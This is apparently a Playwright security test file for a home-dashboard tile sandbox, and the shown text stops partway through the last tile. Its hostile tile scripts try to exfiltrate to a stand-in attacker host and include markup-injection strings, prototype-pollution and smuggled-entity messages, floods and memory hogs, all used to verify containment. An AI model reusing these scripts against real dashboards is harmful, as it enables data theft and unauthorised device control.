/**
 * Custom tiles (#42, docs/CUSTOM-TILES.md): the sandbox, in a real browser.
 *
 * A custom tile is someone else's code on the family's wall. The unit tests
 * hold the bridge to its rules (src/core/custom-tiles.test.js) and the server
 * to the grant (backend/tests/unit/test_custom_tiles.py); this file is the
 * part only a browser can answer: does a hostile tile stay away from the
 * board's page, its cookies and storage, the network, the board's own thread,
 * and every entity it was not given?
 *
 * A tile's code runs in a worker inside a sandboxed frame and draws by
 * describing a tree (tile API 2). So there are two kinds of test here:
 *
 * - **a tile's own reach**: scripts in `TILES` run exactly as a tile does, in
 *   the worker. What they try is what a tile can try.
 * - **behind the renderer**: scripts in `INSIDE` are run by the test in the
 *   frame's page, where only Homeframe's renderer runs. No tile can do that;
 *   they hold the frame's sandbox and policy as the second layer they are.
 *
 * What is real here: the frame document and every header of its response, built
 * by the server's own code (backend/homeframe/tiles/frame.py, with the real
 * relay, renderer and worker API), and the board's bridge
 * (src/core/custom-tiles.js), loaded as the module it is. What is a stand-in:
 * the page around them. `BOARD` below does what pages/window-custom.js does
 * (the same frame attributes, the same judgment of a window message by the
 * bridge's own `messageFrom`, the same hand-over of the port), on a page that
 * holds a cookie, storage and a secret in its DOM, with a service call that
 * only records. No backend runs: the question is the browser's, and this way
 * the spec needs nothing but Node, Python and Chromium.
 *
 * A leak is measured where it would arrive, not by what the tile says of its
 * own attempt: requests at the board's server, anything at all at a second
 * server on another origin, packets at a UDP port, and, for name lookups, the
 * browser's own net log. Each of those has a control (a page with no policy
 * doing the same) so that silence means blocked and not "could not have been
 * seen". It runs in CI as the step `tiles-sandbox` (scripts/tiles-sandbox.sh,
 * docs/CI.md).
 *
 * In three engines (playwright.tiles.config.mjs): Chromium, Firefox and
 * WebKit, and by hand in the tablet app's Android WebView (`ANDROID` below).
 * In WebKit and Android's WebView no tile runs (core/custom-tiles.js
 * `tilesOffHere`): both open a connection to the server a `<link rel="preconnect">`
 * names whatever the page's policy says. There the tests are that a tile never
 * starts and nothing reaches the attacker's server, not even a connection, and
 * the trigger itself, held in every engine (`TILES_OFF`, the tests named "where
 * tiles are off"); the notes on WebKit below are what was seen before. Every other
 * test runs in Chromium and Firefox, with
 * these differences, each said where it
 * is made and in docs/CUSTOM-TILES.md ("In other browsers"):
 *
 * - the two tests "in a wall's kind of browser" read Chromium's own net log
 *   from a profile with Chromium's settings: they run in Chromium only
 *   (`CHROMIUM_ONLY`);
 * - WebKit: a worker of an opaque origin is handed a cache (empty, its own
 *   frame's, gone at the next load: tested); a sandboxed page reads an empty
 *   `document.cookie` where the others throw; a download link reloads the
 *   frame (the tile is stopped for it); a link to a new window opens a
 *   connection to the named server and sends nothing (behind the renderer
 *   only: a tile cannot make a link);
 * - Firefox: a frame refused a navigation keeps its document without loading
 *   anything, so the board is not told and has nothing to stop.
 */

import { execFileSync } from 'node:child_process';
import { createSocket } from 'node:dgram';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';

import { _android, chromium, expect, test as baseTest } from '@playwright/test';

const ROOT = resolve(import.meta.dirname, '../..');
/**
 * In the tablet app's WebView (`HF_TILES_ANDROID=1`, scripts/tiles-webview.sh,
 * playwright.tiles-webview.config.mjs): every test below runs in the WebView of
 * an emulator's tablet app instead of a browser Playwright launched, through
 * adb and the WebView's DevTools socket. The app is set up over ADB to show
 * this spec's server, as a house's server would set it up; the WebView is
 * Chromium, so it is held to Chromium's answers, every one of them. The
 * servers listen in the emulator's container: the emulator reaches them at
 * 10.0.2.2, its address for the machine it runs on (another port is still
 * another origin).
 */
const ANDROID = process.env.HF_TILES_ANDROID === '1';
const ANDROID_PACKAGE = process.env.HF_TILES_ANDROID_PACKAGE || 'app.homeframe.tablet';
/** How the app is used: `room` (a wall's screen, KioskActivity) or `personal` (someone's own, PersonalActivity). */
const ANDROID_USE = process.env.HF_TILES_ANDROID_USE || 'room';
const HOST = ANDROID ? '10.0.2.2' : '127.0.0.1';
/**
 * `HF_TILES_ANDROID_ALL=1`: every test in the WebView anyway, the board stand-in
 * starting tiles where the board would not (`?all`), to see what else differs
 * there; the run that decides is the one without it.
 */
const ANDROID_ALL = ANDROID && process.env.HF_TILES_ANDROID_ALL === '1';
/** Where the board starts no tile (core/custom-tiles.js `tilesOffHere`). */
const tilesOff = (browserName) => browserName === 'webkit' || (ANDROID && !ANDROID_ALL);
/** Where a preconnect hint (and in WebKit a link to a new window) opens a connection whatever the policy. */
const connectsAnyway = (browserName) => browserName === 'webkit' || ANDROID;
const NOT_IN_WEBVIEW = 'launches a Chromium of its own to read its net log; a WebView keeps no net log a test can read (in the WebView the connections that reach the servers are the measure, as in every other test)';
/** The WebView's page, once the app shows it (`androidPage`), and its device. */
let webView = null;
let android = null;
const test = ANDROID
  ? baseTest.extend({
    // Playwright reads a fixture's needs from its first argument: none here.
    // eslint-disable-next-line no-empty-pattern
    page: async ({}, use) => {
      await use(webView);
      // One page for the whole run: what a test listened for goes with it.
      for (const event of ['dialog', 'download', 'popup', 'console']) webView.removeAllListeners(event);
    },
    // eslint-disable-next-line no-empty-pattern
    context: async ({}, use) => {
      await use(webView.context());
      webView.context().removeAllListeners('page');
    },
  })
  : baseTest;
const CHROMIUM_ONLY = 'reads Chromium\'s net log from a profile with Chromium\'s own settings (its early lookups and connections, its "preload pages" switch): Firefox and WebKit keep no such record a test can read, and their sandbox is held by every other test in this file';
const TILES_OFF = 'no tile runs in WebKit or Android\'s WebView (core/custom-tiles.js tilesOffHere, docs/CUSTOM-TILES.md): both open a connection for a preconnect hint whatever the page\'s policy; their tests are the ones named "where tiles are off"';
const BRIDGE = readFileSync(resolve(ROOT, 'frontend/src/core/custom-tiles.js'), 'utf8');

/** What the admin gave the tile under test: one sensor to read, one lamp to toggle. */
const PLACEMENT = {
  id: 't1',
  tile: 'under-test',
  hash: 'a'.repeat(64),
  label: 'Under test',
  runs: true,
  api: 2,
  version: '1.0.0',
  slots: {
    value: { entity: 'sensor.outdoor_temperature', attributes: ['unit_of_measurement'], actions: {} },
    lamp: { entity: 'light.kitchen', attributes: [], actions: { 'light.toggle': {}, 'light.turn_on': { brightness_pct: 'number' } } },
  },
};

/** The board's states: the two the tile was given, and a house it was not. */
const STATES = {
  'sensor.outdoor_temperature': {
    state: '21.5', last_changed: '2026-01-01T00:00:00Z',
    attributes: { friendly_name: 'Outdoor', unit_of_measurement: '°C', secret_attribute: 'attribute-not-declared' },
  },
  'light.kitchen': { state: 'on', attributes: { friendly_name: 'Kitchen', brightness: 200 } },
  'lock.front_door': { state: 'locked', attributes: { friendly_name: 'Front door', code: 'undeclared-entity-secret' } },
  'person.alex': { state: 'home', attributes: { latitude: 1, longitude: 2 } },
};

/**
 * What every tile under test starts with: a way to say what happened. A
 * worker has no page to write on, so the report is drawn like anything else a
 * tile shows: as text nodes, a slice of the JSON in each.
 */
const REPORT = `
    var out = {};
    function show() {
      var text = JSON.stringify(out);
      var columns = [];
      for (var at = 0; at < text.length && columns.length < 5; at += 150 * 12) {
        var chunk = [];
        for (var i = at; i < text.length && i < at + 150 * 12; i += 150) chunk.push({ type: 'text', text: text.slice(i, i + 150), size: 'xs' });
        columns.push({ type: 'column', gap: 'none', children: chunk });
      }
      homeframe.render({ type: 'column', gap: 'none', children: columns });
    }
    function attempt(name, fn) {
      try { var got = fn(); out[name] = 'GOT:' + String(got).slice(0, 60); } catch (error) { out[name] = 'BLOCKED:' + error.name; }
    }
    function later(name, fn) {
      out[name] = 'PENDING';
      try {
        Promise.resolve(fn()).then(
          function (value) { out[name] = 'GOT:' + String(value).slice(0, 60); show(); },
          function (error) { out[name] = 'BLOCKED:' + (error && error.name); show(); }
        );
      } catch (error) { out[name] = 'BLOCKED:' + error.name; }
    }`;

/**
 * The tiles under test. Each is a tile's whole script: it runs in the worker
 * the frame starts (after the API, assets/worker.js). A name that starts with
 * `bare` runs with the API's own removals switched off (`buildFrames`), so
 * what stops it is the policy alone.
 */
const TILES = {
  /** A well-behaved tile: draws its reading, toggles its lamp on a press. */
  good: `
    var pressed = 'Toggle';
    function draw() {
      var value = homeframe.entity('value');
      homeframe.render({ type: 'column', children: [
        { type: 'text', text: value ? value.state + ' ' + value.unit : '–', size: 'xl' },
        { type: 'button', id: 'press', label: pressed, variant: 'outline' }
      ] });
    }
    homeframe.on('press', function () {
      homeframe.call('lamp', 'light.toggle').then(function () { pressed = 'Done'; draw(); });
    });
    homeframe.ready(draw);
    homeframe.onChange(draw);`,

  /** One of every node, every token used: what the renderer makes of a tree. */
  gallery: `
    var level = 40;
    var on = false;
    function draw() {
      homeframe.render({ type: 'column', gap: 's', children: [
        { type: 'row', gap: 'm', justify: 'between', children: [
          { type: 'icon', name: 'thermometer', size: 'l', tone: 'accent' },
          { type: 'text', text: 'Level ' + level, size: 'l', weight: 'bold', grow: true },
          { type: 'toggle', id: 'power', on: on, label: 'Power' }
        ] },
        { type: 'bar', value: level, tone: 'good', label: 'Level' },
        { type: 'gauge', value: level, min: 0, max: 100, text: level + '%', tone: 'warn' },
        { type: 'slider', id: 'level', value: level, min: 0, max: 100, step: 5, label: 'Level' },
        { type: 'button', id: 'reset', variant: 'filled', pressed: on, children: [
          { type: 'row', children: [{ type: 'icon', name: 'power' }, { type: 'text', text: on ? 'On' : 'Off' }] }
        ] }
      ] });
    }
    homeframe.on('power', function (value) { on = value; draw(); });
    homeframe.on('level', function (value) { level = value; draw(); });
    homeframe.on('reset', function () { level = 0; on = false; draw(); });
    homeframe.ready(draw);`,

  /**
   * Everything a hostile tile might try from where it runs. There is no page:
   * what is left is the worker's own globals, the API, and raw messages.
   */
  hostile: `${REPORT}
    ['document', 'window', 'parent', 'top', 'frames', 'localStorage', 'sessionStorage', 'alert', 'open', 'history',
      'Image', 'Audio', 'HTMLElement', 'DOMParser', 'XMLSerializer', 'RTCPeerConnection', 'SharedWorker', 'HomeframeApp'].forEach(function (name) {
      out['has-' + name] = typeof self[name];
    });
    ['sendBeacon', 'clipboard', 'mediaDevices', 'geolocation', 'serviceWorker', 'credentials', 'bluetooth', 'usb', 'serial', 'hid', 'share'].forEach(function (name) {
      out['navigator-' + name] = typeof navigator[name];
    });
    out.origin = String(self.origin);
    out.location = String(self.location.href).slice(0, 12);
    attempt('locationAssign', function () { self.location = '__EVIL__/evil?worker-location'; return String(self.location.href).slice(0, 5); });
    attempt('locationHref', function () { self.location.href = '__EVIL__/evil?worker-href'; return String(self.location.href).slice(0, 5); });
    attempt('evalString', function () { return eval('1 + 1'); });
    attempt('newFunction', function () { return new Function('return 2')(); });
    attempt('timerString', function () { return setTimeout('self.__timer = 1', 0), 'set'; });
    attempt('fetch', function () { return fetch('__BASE__/api/secret'); });
    attempt('xhr', function () { var x = new XMLHttpRequest(); x.open('GET', '__BASE__/api/secret?xhr'); x.send(); return 'sent'; });
    attempt('webSocket', function () { new WebSocket('__WS__/evil?ws'); return 'constructed'; });
    attempt('eventSource', function () { new EventSource('__EVIL__/evil?event-source'); return 'made'; });
    attempt('importScripts', function () { importScripts('__EVIL__/evil?import'); return 'ran'; });
    attempt('worker', function () { new Worker(URL.createObjectURL(new Blob(['1']))); return 'made'; });
    attempt('indexedDB', function () { return indexedDB.open('x'); });
    attempt('caches', function () { return caches.open('x'); });
    attempt('broadcast', function () { return new BroadcastChannel('hf'); });
    attempt('close', function () { self.close(); return 'closed'; });
    attempt('apiFrozen', function () { homeframe.call = function () {}; self.homeframe = {}; return Object.isFrozen(homeframe) && typeof self.homeframe.render; });
    show();
    homeframe.ready(function (context) {
      out.timer = String(self.__timer);
      out.entitiesGiven = Object.keys(context.entities || {}).sort().join(',');
      out.lock = JSON.stringify(homeframe.entity('lock'));
      out.byEntityId = JSON.stringify(homeframe.entity('lock.front_door'));
      out.valueSeen = JSON.stringify(homeframe.entity('value'));
      out.contextKeys = Object.keys(context).sort().join(',');
      var calls = [
        ['undeclaredSlot', 'lock', 'lock.unlock', {}],
        ['undeclaredAction', 'lamp', 'light.turn_off', {}],
        ['otherDomain', 'lamp', 'lock.unlock', {}],
        ['smuggledEntity', 'lamp', 'light.turn_on', { entity_id: 'lock.front_door' }],
        ['allowed', 'lamp', 'light.turn_on', { brightness_pct: 40 }]
      ];
      var left = calls.length;
      calls.forEach(function (c) {
        homeframe.call(c[1], c[2], c[3]).then(
          function () { out[c[0]] = 'DONE'; },
          function (error) { out[c[0]] = 'REFUSED:' + error.code; }
        ).then(function () { left -= 1; if (!left) { out.calls = 'answered'; show(); } });
      });
      // Around the API, as a raw message: a call that names another entity outright.
      postMessage({ v: 2, type: 'call', id: 9001, slot: 'lamp', action: 'light.toggle', data: {}, entity: 'lock.front_door', target: { entity_id: 'lock.front_door' } });
      show();
    });`,

  /**
   * The worker's ways to the network, with the API's removals switched off:
   * the policy the worker inherits is all that stands here. `__EVIL__` is
   * another server (another origin): anything that arrives there is a leak.
   */
  'bare-network': `${REPORT}
    var EVIL = '__EVIL__';
    out.settled = false;
    attempt('evalString', function () { return eval('1 + 1'); });
    attempt('newFunction', function () { return new Function('return 2')(); });
    attempt('importRemote', function () { importScripts(EVIL + '/evil?import-remote'); return 'ran'; });
    attempt('importBlob', function () { importScripts(URL.createObjectURL(new Blob(['self.__blob = 1']))); return 'ran:' + self.__blob; });
    attempt('importData', function () { importScripts('data:text/javascript,self.__data = 1'); return 'ran:' + self.__data; });
    later('fetch', function () { return fetch(EVIL + '/evil?fetch').then(function () { return 'answered'; }); });
    later('fetchNoCors', function () { return fetch(EVIL + '/evil?fetch-no-cors', { mode: 'no-cors', keepalive: true }).then(function () { return 'answered'; }); });
    later('fetchBoard', function () { return fetch('__BASE__/api/secret?worker', { credentials: 'include' }).then(function () { return 'answered'; }); });
    later('xhr', function () {
      return new Promise(function (ok, no) {
        var x = new XMLHttpRequest();
        x.onload = function () { ok('answered'); };
        x.onerror = function () { no(new Error('refused')); };
        x.open('GET', EVIL + '/evil?xhr');
        x.send();
      });
    });
    later('webSocket', function () {
      return new Promise(function (ok, no) {
        var socket = new WebSocket('__WS__/evil?ws');
        socket.onopen = function () { ok('open'); };
        socket.onerror = function () { no(new Error('refused')); };
      });
    });
    later('eventSource', function () {
      return new Promise(function (ok, no) {
        var source = new EventSource(EVIL + '/evil?event-source');
        source.onopen = function () { ok('open'); };
        source.onerror = function () { no(new Error('refused')); };
      });
    });
    attempt('webTransport', function () { new WebTransport('https://127.0.0.1:1/evil'); return 'made'; });
    attempt('beacon', function () { return navigator.sendBeacon(EVIL + '/evil?beacon', 'x'); });
    // A worker of its own: the same policy goes with it.
    later('nestedBlob', function () {
      return new Promise(function (ok, no) {
        var code = 'fetch("' + EVIL + '/evil?nested-blob").then(function () { postMessage("GOT"); }, function () { postMessage("BLOCKED"); });'
          + 'try { importScripts("' + EVIL + '/evil?nested-import"); postMessage("IMPORTED"); } catch (error) { /* blocked */ }';
        var nested = new Worker(URL.createObjectURL(new Blob([code])));
        nested.onmessage = function (event) { if (event.data === 'BLOCKED') no(new Error('refused')); else ok(event.data); };
        nested.onerror = function () { no(new Error('never ran')); };
      });
    });
    later('nestedData', function () {
      return new Promise(function (ok, no) {
        var nested = new Worker('data:text/javascript,fetch("' + EVIL + '/evil?nested-data").then(function(){postMessage(1)},function(){postMessage(0)})');
        nested.onmessage = function (event) { if (event.data) ok('GOT'); else no(new Error('refused')); };
        nested.onerror = function () { no(new Error('never ran')); };
      });
    });
    later('nestedRemote', function () {
      return new Promise(function (ok, no) {
        var nested = new Worker(EVIL + '/evil?nested-remote');
        nested.onmessage = function () { ok('GOT'); };
        nested.onerror = function () { no(new Error('never ran')); };
      });
    });
    // Doors a worker has that a list of removals could forget: a font, a module, a stream.
    later('fontFace', function () { return new FontFace('leak', 'url(' + EVIL + '/evil?font-face)').load().then(function () { return 'loaded'; }); });
    later('importDynamic', function () { return import(EVIL + '/evil?dynamic-import').then(function () { return 'ran'; }); });
    later('importDynamicData', function () { return import('data:text/javascript,self.__module = 1').then(function () { return 'ran:' + self.__module; }); });
    later('importDynamicBlob', function () { return import(URL.createObjectURL(new Blob(['self.__module = 2'], { type: 'text/javascript' }))).then(function () { return 'ran:' + self.__module; }); });
    later('moduleWorker', function () {
      return new Promise(function (ok, no) {
        var nested = new Worker(URL.createObjectURL(new Blob(['import "' + EVIL + '/evil?module-import"; postMessage("IMPORTED");'], { type: 'text/javascript' })), { type: 'module' });
        nested.onmessage = function () { ok('IMPORTED'); };
        nested.onerror = function () { no(new Error('never ran')); };
      });
    });
    later('sharedWorker', function () {
      return new Promise(function (ok, no) {
        var shared = new SharedWorker(URL.createObjectURL(new Blob(['onconnect = function (e) { fetch("' + EVIL + '/evil?shared-worker").then(function () { e.ports[0].postMessage(1); }, function () { e.ports[0].postMessage(0); }); };'])));
        shared.port.onmessage = function (event) { if (event.data) ok('GOT'); else no(new Error('refused')); };
        shared.onerror = function () { no(new Error('never ran')); };
      });
    });
    later('webSocketStream', function () { return new WebSocketStream('__WS__/evil?ws-stream').opened.then(function () { return 'open'; }); });
    later('wasm', function () { return WebAssembly.compile(new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0])).then(function () { return 'compiled'; }); });
    // What the device offers a worker: none of it is a way out, and none is given to a frame with no origin.
    later('locks', function () { return navigator.locks.request('hf', function () { return 'held'; }); });
    attempt('notification', function () { return Notification.permission + ':' + typeof new Notification('x'); });
    later('usb', function () { return navigator.usb.getDevices().then(function (list) { return 'devices:' + list.length; }); });
    later('hid', function () { return navigator.hid.getDevices().then(function (list) { return 'devices:' + list.length; }); });
    later('serial', function () { return navigator.serial.getPorts().then(function (list) { return 'ports:' + list.length; }); });
    later('gpu', function () { return navigator.gpu.requestAdapter().then(function (adapter) { return adapter ? 'adapter' : 'none'; }); });
    attempt('sharedMemory', function () { return typeof SharedArrayBuffer + ':' + self.crossOriginIsolated; });
    attempt('indexedDB', function () { return indexedDB.open('x'); });
    later('caches', function () { return caches.open('x').then(function () { return 'opened'; }); });
    later('storage', function () { return navigator.storage.getDirectory().then(function () { return 'directory'; }); });
    later('cookieStore', function () { return cookieStore.getAll().then(function (all) { return 'cookies:' + all.length; }); });
    setTimeout(function () { out.settled = true; show(); }, 4000);
    show();`,

  /**
   * Markup, addresses and styles in every place a tree takes text. Each is
   * valid text, so it is drawn: as the characters they are.
   */
  markup: `
    var EVIL = '__EVIL__';
    var bad = [
      '<link rel="dns-prefetch" href="//leak-text-dns.hf-tile-test.example">',
      '<link rel="preconnect" href="' + EVIL + '/evil?text-preconnect">',
      '<link rel="prerender" href="' + EVIL + '/evil?text-prerender">',
      '<a href="' + EVIL + '/evil?text-a" ping="' + EVIL + '/evil?text-ping">x</a>',
      '<img src="' + EVIL + '/evil?text-img" onerror="top.x=1">',
      '<meta http-equiv="refresh" content="0;url=' + EVIL + '/evil?text-meta">',
      '<form action="' + EVIL + '/evil"><input name=a></form>',
      '<script>fetch("' + EVIL + '/evil?text-script")</scr' + 'ipt>',
      '<style>body{background:url(' + EVIL + '/evil?text-style)}</style>',
      '<iframe src="' + EVIL + '/evil?text-frame"></iframe>',
      'javascript:alert(1)',
      EVIL + '/evil?text-bare-url'
    ];
    homeframe.ready(function () {
      homeframe.render({ type: 'column', gap: 'none', children: [
        { type: 'column', gap: 'none', children: bad.map(function (text) { return { type: 'text', text: text.slice(0, 160), size: 'xs' }; }) },
        { type: 'button', id: 'b', label: bad[0].slice(0, 60) },
        { type: 'toggle', id: 't', on: true, label: bad[3].slice(0, 60) },
        { type: 'slider', id: 's', value: 1, label: bad[4].slice(0, 60) },
        { type: 'bar', value: 1, label: bad[5].slice(0, 60) },
        { type: 'gauge', value: 1, label: bad[6].slice(0, 60), text: '<b>x</b>' }
      ] });
    });`,

  /** Sends trees that are not trees: elements and fields that do not exist. Three and it is stopped. */
  smuggle: `
    var EVIL = '__EVIL__';
    homeframe.ready(function () {
      homeframe.render({ type: 'text', text: 'before' });
      setTimeout(function () {
        homeframe.render({ type: 'column', children: [{ type: 'link', rel: 'prerender', href: EVIL + '/evil?tree-link' }] });
        homeframe.render({ type: 'text', text: 'x', href: EVIL + '/evil?tree-href', style: 'background:url(' + EVIL + '/evil?tree-style)' });
        homeframe.render({ type: 'img', src: EVIL + '/evil?tree-img' });
        homeframe.render({ type: 'text', text: 'after' });
      }, 600);
    });`,

  /** More calls than any tile needs, each a well-formed, approved one: only the rate is wrong. */
  flood: `
    homeframe.ready(function () {
      for (var i = 1; i <= 500; i += 1) postMessage({ v: 2, type: 'call', id: i, slot: 'lamp', action: 'light.toggle', data: {} });
    });`,

  /** Redraws as fast as it can: none of it reaches the board, all of it lands on the frame. */
  'flood-render': `
    homeframe.ready(function () {
      var n = 0;
      setInterval(function () { for (var i = 0; i < 50; i += 1) { n += 1; homeframe.render({ type: 'text', text: 'frame ' + n }); } }, 5);
    });`,

  /** A loop that never yields, once it has drawn. */
  spin: `
    homeframe.ready(function () {
      homeframe.render({ type: 'text', text: 'spinning' });
      setTimeout(function () { for (;;) { /* never yields */ } }, 300);
    });`,

  /** A loop that never yields, from its first line: it never even hears the board. */
  'spin-first': `for (;;) { /* never yields */ }`,

  /** Spins while posting as much as it can: the loop and the flood together. */
  'spin-shout': `
    homeframe.ready(function () {
      var big = new Array(150).join('x');
      for (;;) { postMessage({ v: 2, type: 'render', tree: { type: 'text', text: big } }); }
    });`,

  /** Messages built to confuse the frame and the bridge, sent raw. */
  confuse: `
    homeframe.ready(function () {
      homeframe.render({ type: 'text', text: 'sent' });
      var polluted = JSON.parse('{"__proto__": {"polluted": "yes"}, "brightness_pct": 5}');
      var deep = {}; var at = deep; for (var i = 0; i < 2000; i += 1) { at.next = {}; at = at.next; }
      var cyclic = {}; cyclic.self = cyclic;
      var messages = [
        { v: 2, type: 'call', id: 1, slot: 'lamp', action: 'light.turn_on', data: polluted },
        { v: 2, type: 'call', id: 2, slot: '__proto__', action: 'light.toggle', data: {} },
        { v: 2, type: 'call', id: 3, slot: 'constructor', action: 'light.toggle', data: {} },
        { v: 2, type: 'call', id: 4, slot: 'lamp', action: 'constructor.name', data: {} },
        { v: 2, type: 'call', id: 5, slot: 'lamp', action: 'light.toggle', data: deep },
        { v: 2, type: 'call', id: 6, slot: 'lamp', action: 'light.toggle', data: cyclic },
        { v: 2, type: 'call', id: 7, slot: 'lamp', action: 'light.turn_on', data: { brightness_pct: new Number(5) } },
        { v: 2, type: 'call', id: 8, slot: ['lamp'], action: 'light.toggle', data: {} },
        { v: 2, type: 'call', id: 9, slot: 'lamp', action: 'light.turn_on', data: [['entity_id', 'lock.front_door']] },
        { v: 2, type: 'call', id: 10, slot: 'lamp', action: 'light.turn_on', data: new Map([['entity_id', 'lock.front_door']]) },
        { v: 2, type: 'call', id: 11, slot: 'lamp', action: 'light.toggle\\n', data: {} },
        { v: 2, type: 'call', id: 12, slot: 'lamp', action: 'light.toggle', data: { toString: 'x', valueOf: 'y' } },
        // The frame's own words, and the board's: a tile saying them changes nothing.
        { v: 2, type: 'stop', reason: 'crash' },
        { v: 2, type: 'pong', n: 1 },
        { v: 2, type: 'init', entities: { lock: { state: 'unlocked' } } },
        { hf: 'frame', v: 1, type: 'port' }
      ];
      for (var n = 0; n < messages.length; n += 1) { try { postMessage(messages[n]); } catch (error) { /* not cloneable */ } }
    });`,

  /** Good messages with things riding along: ports, buffers, a canvas, in the message and in its transfer list. */
  stowaway: `
    homeframe.ready(function () {
      var answered = 0;
      function channel() { var c = new MessageChannel(); c.port2.onmessage = function () { answered += 1; }; return c.port1; }
      var a = channel(); var b = channel(); var c = channel();
      var buffer = new ArrayBuffer(1024 * 1024);
      var canvas = new OffscreenCanvas(2, 2);
      postMessage({ v: 2, type: 'hello', api: 2, port: a }, [a]);
      postMessage({ v: 2, type: 'call', id: 1, slot: 'lamp', action: 'light.turn_on', data: { brightness_pct: 5 }, port: b, buffer: buffer, canvas: canvas }, [b, buffer, canvas]);
      postMessage({ v: 2, type: 'render', tree: { type: 'text', text: 'with a port' }, port: c }, [c]);
      setTimeout(function () { homeframe.render({ type: 'text', text: 'ports answered: ' + answered }); }, 1500);
    });`,

  /** Messages of sixteen megabytes each, in every place one fits. Two are not trees (two strikes, not three). */
  heavy: `
    homeframe.ready(function () {
      homeframe.render({ type: 'text', text: 'before' });
      setTimeout(function () {
        var big = new Array(16 * 1024 * 1024 + 1).join('x');
        postMessage({ v: 2, type: 'hello', api: 2, pad: big });
        postMessage({ v: 2, type: 'call', id: 1, slot: 'lamp', action: 'light.toggle', data: {}, pad: big });
        postMessage({ v: 2, type: 'render', tree: { type: 'text', text: big } });
        postMessage({ v: 2, type: 'render', tree: { type: 'column', children: [{ type: 'text', text: 'x', pad: big }] } });
        homeframe.render({ type: 'text', text: 'after' });
      }, 300);
    });`,

  /** Busy for a second, yields for an instant, for ever: every beat is answered, each a second late. */
  patient: `
    homeframe.ready(function () {
      homeframe.render({ type: 'text', text: 'patient' });
      function burn() { var end = Date.now() + 1000; while (Date.now() < end) { /* busy */ } setTimeout(burn, 0); }
      burn();
    });`,

  /** Busy in turns too short for the busy budget to see: a fifth of a second's worth of beats waits 20 ms at most. */
  sly: `
    homeframe.ready(function () {
      homeframe.render({ type: 'text', text: 'sly' });
      function burn() { var end = Date.now() + 20; while (Date.now() < end) { /* busy */ } setTimeout(burn, 0); }
      burn();
    });`,

  /**
   * Takes memory at a pace a test can afford (about 13 MB a second, touched so
   * it is real), busy for the rest of each turn as a tile filling memory is.
   */
  grow: `
    homeframe.ready(function () {
      homeframe.render({ type: 'text', text: 'growing' });
      var keep = [];
      function step() {
        var end = Date.now() + 300;
        var block = new Uint8Array(4 * 1024 * 1024);
        for (var i = 0; i < block.length; i += 4096) block[i] = 1;
        keep.push(block);
        while (Date.now() < end) { /* the rest of its turn */ }
        setTimeout(step, 0);
      }
      step();
    });`,

  /**
   * A cache, where a browser hands a worker of an opaque origin one (WebKit):
   * what is in it at the start, and after this tile wrote to it. The key is
   * the tile's own name, so two tiles sharing a cache would count each other's.
   */
  'bare-cache': `${REPORT}
    out.settled = false;
    homeframe.ready(function (context) {
      var key = 'http://cache.hf-tile-test.example/' + context.tile;
      later('kept', function () {
        return caches.open('hf').then(function (cache) {
          return cache.keys().then(function (before) {
            return cache.put(key, new Response('written'))
              .then(function () { return new Promise(function (ok) { setTimeout(ok, 1500); }); })
              .then(function () { return cache.keys(); })
              .then(function (after) { return before.length + ' before, ' + after.length + ' after'; });
          });
        });
      });
      setTimeout(function () { out.settled = true; show(); }, 2500);
      show();
    });`,

  /** Takes memory until something gives: buffers (outside the script heap), touched so they are real. */
  'hog-buffers': `
    homeframe.ready(function () {
      homeframe.render({ type: 'text', text: 'hogging' });
      var keep = [];
      setInterval(function () {
        try { var b = new Uint8Array(64 * 1024 * 1024); for (var i = 0; i < b.length; i += 4096) b[i] = 1; keep.push(b); } catch (error) { homeframe.render({ type: 'text', text: 'refused at ' + keep.length * 64 + ' MB' }); }
      }, 20);
    });`,

  /** The same with the script heap itself. */
  'hog-heap': `
    homeframe.ready(function () {
      homeframe.render({ type: 'text', text: 'hogging' });
      var keep = [];
      setInterval(function () { for (var n = 0; n < 20; n += 1) { var row = []; for (var i = 0; i < 100000; i += 1) row.push({ i: i }); keep.push(row); } }, 10);
    });`,

  /**
   * For a browser with an ordinary profile, a camera and every permission
   * granted to the board: hostnames only this tile knows, in everything a
   * worker and a tree could carry them in, and the device's own features.
   * The API's removals are off: the policy alone.
   */
  'bare-names': `${REPORT}
    out.settled = false;
    var host = function (kind) { return 'http://leak-' + kind + '.hf-tile-test.example'; };
    later('fetch', function () { return fetch(host('fetch') + '/'); });
    later('fetchNoCors', function () { return fetch(host('fetch-no-cors') + '/', { mode: 'no-cors' }); });
    attempt('xhr', function () { var x = new XMLHttpRequest(); x.open('GET', host('xhr') + '/'); x.send(); return 'sent'; });
    attempt('webSocket', function () { new WebSocket('ws://leak-ws.hf-tile-test.example/'); return 'made'; });
    attempt('eventSource', function () { new EventSource(host('event-source') + '/'); return 'made'; });
    attempt('importScripts', function () { importScripts(host('import') + '/x.js'); return 'ran'; });
    attempt('worker', function () { new Worker(host('worker') + '/x.js'); return 'made'; });
    attempt('nested', function () { new Worker(URL.createObjectURL(new Blob(['fetch("' + host('nested') + '/")']))); return 'made'; });
    attempt('beacon', function () { return navigator.sendBeacon(host('beacon') + '/', 'x'); });
    later('fontFace', function () { return new FontFace('leak', 'url(' + host('font-face') + '/x.woff2)').load(); });
    later('importDynamic', function () { return import(host('dynamic-import') + '/x.js'); });
    attempt('moduleWorker', function () { new Worker(URL.createObjectURL(new Blob(['import "' + host('module-import') + '/x.js";'], { type: 'text/javascript' })), { type: 'module' }); return 'made'; });
    attempt('sharedWorker', function () { new SharedWorker(host('shared-worker') + '/x.js'); return 'made'; });
    attempt('webSocketStream', function () { new WebSocketStream('ws://leak-ws-stream.hf-tile-test.example/'); return 'made'; });
    attempt('webTransport', function () { new WebTransport('https://leak-web-transport.hf-tile-test.example/'); return 'made'; });
    attempt('webrtc', function () { new RTCPeerConnection({ iceServers: [{ urls: 'stun:leak-stun.hf-tile-test.example:3478' }, { urls: 'stun:127.0.0.1:__STUN__' }] }); return 'made'; });
    later('camera', function () { return navigator.mediaDevices.getUserMedia({ video: true }).then(function () { return 'stream'; }); });
    later('microphone', function () { return navigator.mediaDevices.getUserMedia({ audio: true }).then(function () { return 'stream'; }); });
    later('geolocation', function () { return new Promise(function (ok, no) { navigator.geolocation.getCurrentPosition(function () { ok('position'); }, function () { no(new Error('denied')); }); }); });
    later('clipboardRead', function () { return navigator.clipboard.readText().then(function () { return 'read'; }); });
    later('clipboardWrite', function () { return navigator.clipboard.writeText('leak').then(function () { return 'written'; }); });
